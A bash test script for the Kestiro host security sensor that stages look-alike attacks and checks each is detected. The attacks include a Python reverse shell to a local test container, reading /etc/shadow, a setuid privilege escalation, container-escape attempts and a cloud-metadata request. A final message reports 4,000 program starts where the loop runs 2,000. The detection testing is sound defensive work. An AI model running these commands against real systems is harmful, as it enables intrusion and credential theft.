#!/usr/bin/env bash
# Kestiro Copyright 2026. Licensed under the Apache License, Version 2.0.
#
# host-lab.sh <kestiro program>: runs the host sensor on this Linux server and gives it harmless look-alikes of the
# attacks it must see (MON-001), then ordinary work it must stay quiet about, then measures its cost. Needs root rights
# through sudo, Docker and python3. Everything it starts is named kb-w2-runtime-host-*, and it removes all of it.
#
# FALLBACK=1 takes the rights for eBPF away from the sensor, so that it uses the older kernel interfaces.
set -u
K=$(realpath "$1"); W=$(mktemp -d); PRE=kb-w2-runtime-host-; IMG=alpine:3.22
export HOME=$W KESTIRO_HOME=$W/k
FAILED=0
kestiro() { sudo HOME="$W" KESTIRO_HOME="$W/k" "$K" --no-update "$@"; }
cleanup() {
  [ -n "${SENSOR:-}" ] && sudo kill -INT "$SENSOR" 2>/dev/null
  docker ps -aq --filter "name=^$PRE" | xargs -r docker rm -f >/dev/null
  sudo rm -rf "$W"
}
trap cleanup EXIT
check() { if [ "$2" = "$3" ]; then echo "ok   $1"; else echo "FAIL $1: $2, not $3"; FAILED=1; fi; }
run() { docker run --rm -m 128m --name "$PRE$1" "$IMG" sh -c "$2" >/dev/null 2>&1; }

rights=()
[ -n "${FALLBACK:-}" ] && rights=(setpriv --bounding-set=-bpf,-perfmon,-sys_admin --inh-caps=-bpf,-perfmon,-sys_admin)
sudo HOME="$W" KESTIRO_HOME="$W/k" "${rights[@]}" "$K" --no-update runtime sensor run >"$W/out" 2>&1 &
for _ in $(seq 40); do grep -q "is watching" "$W/out" && break; sleep 1; done
SENSOR=$(pgrep -f "^$K --no-update runtime sensor run" | head -1)
grep -m1 "is watching" "$W/out" || { cat "$W/out"; exit 1; }

# The far end of the harmless connections.
docker run -d --rm -m 64m --name ${PRE}far "$IMG" sh -c 'nc -lk -p 3333 -e cat & while :; do (echo "id; exit"; sleep 1) | nc -l -p 9001; done' >/dev/null
FAR=$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' ${PRE}far)
sleep 1

cat >"$W/shell.py" <<P
import os, socket
s = socket.create_connection(("$FAR", 9001))
for i in range(3): os.dup2(s.fileno(), i)
os.execv("/bin/sh", ["sh"])
P
cp "$(command -v sleep)" "$W/xmrig"
cp "$(readlink -f "$(command -v python3)")" "$W/nginx"
{
  timeout 5 python3 "$W/shell.py"                                                 # a shell fed by another computer, with an innocent command line
  timeout 5 "$W/xmrig" 1 # by its name
  timeout 5 python3 -c 'import time; time.sleep(1)' -o stratum+tcp://pool.example.invalid:1 # by its arguments
  "$W/nginx" -c 'import subprocess; subprocess.run(["sh", "-c", "sleep 0.3"])'    # a web server starts a shell
  sudo python3 -c 'open("/etc/shadow").close()'                                   # reads nothing
  timeout 3 python3 -c "import socket, time; socket.create_connection(('$FAR', 3333)); time.sleep(2.5)"
} >/dev/null 2>&1
# In containers without extra rights: every attempt is refused by the kernel, and must still be seen.
run root 'cp /usr/bin/iconv /tmp/up; chmod 4755 /tmp/up; adduser -D u; su u -c "sleep 1 | /tmp/up -f UTF-8 -t UTF-8"'
for try in "unshare -Ur true" "mount -t tmpfs none /mnt" "nsenter -t 1 -m true"; do run "escape" "$try; sleep 0.3"; done
# Without eBPF the sensor reads the connections once a second, and says so in "sensor status": there the container stays.
run meta "nc -w 3 169.254.169.254 80 </dev/null; ${FALLBACK:+sleep 1.5}"
sleep 3

kestiro runtime events --limit 500 --json >"$W/events.json"
python3 - "$W/events.json" "${FALLBACK:-}" <<'P'
import json, sys
d = json.load(open(sys.argv[1]))
ev = d if isinstance(d, list) else d["events"]
want = {"host.reverse_shell": "a shell is fed by another computer", "host.crypto_miner": "a crypto miner starts", "host.web_shell": "a web server starts a shell",
        "host.sensitive_file": "a program opens the password file", "host.mining_pool": "a connection to a mining pool", "host.privilege_escalation": "a program gains root rights",
        "host.container_escape": "attempts to leave a container", "host.metadata_from_container": "a container asks for cloud keys"}
bad = 0
for rule, what in want.items():
    got = [e for e in ev if e["rule_id"] == rule]
    print("%s %s: %s" % ("ok  " if got else "FAIL", what, sorted({(e["detail"].get("comm") or "", e.get("sample", "")[:60]) for e in got})[:6]))
    bad += not got
sys.exit(1 if bad else 0)
P
[ $? = 0 ] || FAILED=1

# Ordinary work: containers, package lists, sign-ins, builds.
last=$(python3 -c "import json,sys; d=json.load(open('$W/events.json')); e=d if isinstance(d,list) else d['events']; print(max([x['id'] for x in e] or [0]))")
for i in 1 2 3; do run "work" 'apk info >/dev/null; ls -laR /etc >/dev/null; id; su nobody -s /bin/sh -c id; ping -c1 127.0.0.1'; done
sudo true; sudo -u nobody id >/dev/null; python3 -c 'import subprocess; [subprocess.run(["sh","-c","true"]) for _ in range(20)]'
git --version >/dev/null; bash -lc 'ls /usr/bin | sort | wc -l' >/dev/null; sudo systemctl is-system-running >/dev/null; curl -s -m 5 -o /dev/null http://"$FAR":3333/ </dev/null || true
sleep 2
kestiro runtime events --limit 500 --json | python3 -c "
import json, sys
d = json.load(sys.stdin); ev = [e for e in (d if isinstance(d, list) else d['events']) if e['id'] > int('$last') and e['rule_id'] != 'host.mining_pool']
print('%s ordinary work raises no alarm: %s' % ('FAIL' if ev else 'ok  ', [(e['rule_id'], e.get('sample', '')[:80]) for e in ev[:5]])); sys.exit(1 if ev else 0)" || FAILED=1

# Cost: about 200 program starts a second, with and without the sensor.
ticks() { sudo awk '{print $14+$15}' "/proc/$1/stat"; }
work() { local s=$(date +%s%N) i; for ((i = 0; i < 2000; i++)); do /bin/true; sleep 0.004; done; echo $((($(date +%s%N) - s) / 1000000)); }
t0=$(ticks "$SENSOR"); on=$(work); t1=$(ticks "$SENSOR")
load=$(python3 -c "print('%.2f' % (($t1-$t0)*1000.0/$(getconf CLK_TCK)/$on*100))")
sleep 20; t2=$(ticks "$SENSOR"); idle=$(python3 -c "print('%.2f' % (($t2-$t1)*1000.0/$(getconf CLK_TCK)/20000*100))")
echo "     memory $(sudo awk '/VmRSS/{print $2}' "/proc/$SENSOR/status") kB"
sudo kill -INT "$SENSOR"; for _ in $(seq 15); do sudo kill -0 "$SENSOR" 2>/dev/null || break; sleep 1; done
check "the sensor stops when asked" "$(pgrep -f "^$K --no-update runtime sensor run" | wc -l)" 0
SENSOR=
off=$(work)
echo "     4,000 program starts took $on ms with and $off ms without the sensor"
cores=$(nproc); share=$(python3 -c "print('%.2f' % ($load/$cores))")
check "the sensor uses less than 3% of this computer ($share%: $load% of one of $cores processors during 4,000 program starts, $idle% at rest)" "$(python3 -c "print($share < 3)")" True
exit $FAILED
